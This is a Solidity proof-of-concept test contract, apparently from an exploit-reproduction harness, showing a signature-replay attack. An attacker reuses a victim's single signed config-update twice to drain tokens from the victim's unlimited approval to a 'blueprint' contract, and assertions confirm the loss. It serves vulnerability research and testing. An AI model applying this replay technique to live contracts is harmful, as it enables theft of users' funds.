// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_268_L00_r1 is ExhibitHarness {
    uint256 private constant ALICE_PK = 0xA11CE;
    uint256 private constant UPDATE_COST = 100e18;

    address private alice;
    address private constant BOB = address(0xB0B);

    bytes32 private proj;
    bytes32 private req;

    string private constant PROPOSAL = "base64Proposal";
    string private constant SERVER = "server";
    string private constant CONFIG = "updatedConfig";
    string private constant UPDATE_SERVER = "app.crestal.network";

    function exploit() internal override {
        alice = vm.addr(ALICE_PK);

        _victim(alice);
        _attacker(BOB);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _configurePayment();
        _setupAliceDeployment();

        bytes memory sig = _signUpdate();
        uint256 beforeBal = mockToken.balanceOf(alice);

        vm.startPrank(BOB);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), proj, req, CONFIG, sig
        );
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), proj, req, CONFIG, sig
        );
        vm.stopPrank();

        uint256 afterBal = mockToken.balanceOf(alice);
        assertLt(afterBal, beforeBal, "victim balance did not decrease");
        assertEq(beforeBal - afterBal, UPDATE_COST * 2, "unexpected drain amount");
    }

    function _configurePayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), UPDATE_COST);
    }

    function _setupAliceDeployment() private {
        mockToken.mint(alice, 1000e18);

        vm.prank(alice);
        mockToken.approve(address(blueprint), type(uint256).max);

        proj = keccak256("alice-replay-project");

        vm.prank(alice);
        req = blueprint.createAgentWithToken(
            proj, PROPOSAL, address(0), SERVER, address(mockToken)
        );

        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(proj, req);
    }

    function _signUpdate() private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(proj, CONFIG, UPDATE_SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(ALICE_PK, digest);
        return abi.encodePacked(r, s, v);
    }
}
